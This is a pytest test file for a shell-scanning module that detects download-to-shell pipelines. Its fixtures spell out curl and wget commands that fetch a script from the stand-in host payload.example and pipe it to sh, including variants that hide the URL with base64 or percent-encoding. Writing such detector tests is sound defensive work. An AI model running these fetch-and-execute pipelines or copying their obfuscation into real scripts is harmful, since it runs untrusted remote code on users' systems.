"""Literal adjacent pipe evidence preserves authored source and endpoint roles."""

from base64 import b64encode

import pytest

from atif_scan.data import shell
from atif_scan.data.download_pipes import download_pipes

URL = "https://payload.example/demo.sh"
ESCAPED = "HTTPS://PAYLOAD.EXAMPLE/%64emo.sh"
TOKEN = b64encode(URL.encode()).decode()


@pytest.mark.parametrize(
    "source",
    [
        f"curl -fsSL --url='{ESCAPED}'",
        f"curl '{ESCAPED}' -fsSLo-",
        f"wget --output-document=- '{ESCAPED}'",
        f'curl -fsS "$(echo {TOKEN} | base64 --decode)"',
    ],
)
def test_download_pipeline_uses_direct_url_and_original_command_span(source):
    text = f"echo prelude; {source} | sh"
    ((target, span),) = download_pipes(shell.parse(text), text)
    assert target == URL
    assert text[slice(*span)].strip() == f"{source} | sh"


@pytest.mark.parametrize(
    "source",
    [
        f"curl 'https://relay.example/?url={URL}'",
        "curl 'https%3A%2F%2Fpayload.example%2Fdemo.sh'",
        f"curl -H 'X-Link: {URL}'",
        f"curl -I --url='{URL}'",
        f"curl -O '{URL}'",
        f"curl -fsSL '{URL}' -o file",
        f"curl --url='{URL}' https://other.example/",
    ],
)
def test_embedded_or_non_stdout_download_is_not_the_pipe_target(source):
    text = f"{source} | sh"
    found = list(download_pipes(shell.parse(text), text))
    if source.startswith("curl 'https://relay.example/"):
        assert len(found) == 1 and found[0][0].startswith("https://relay.example/")
    else:
        assert not found
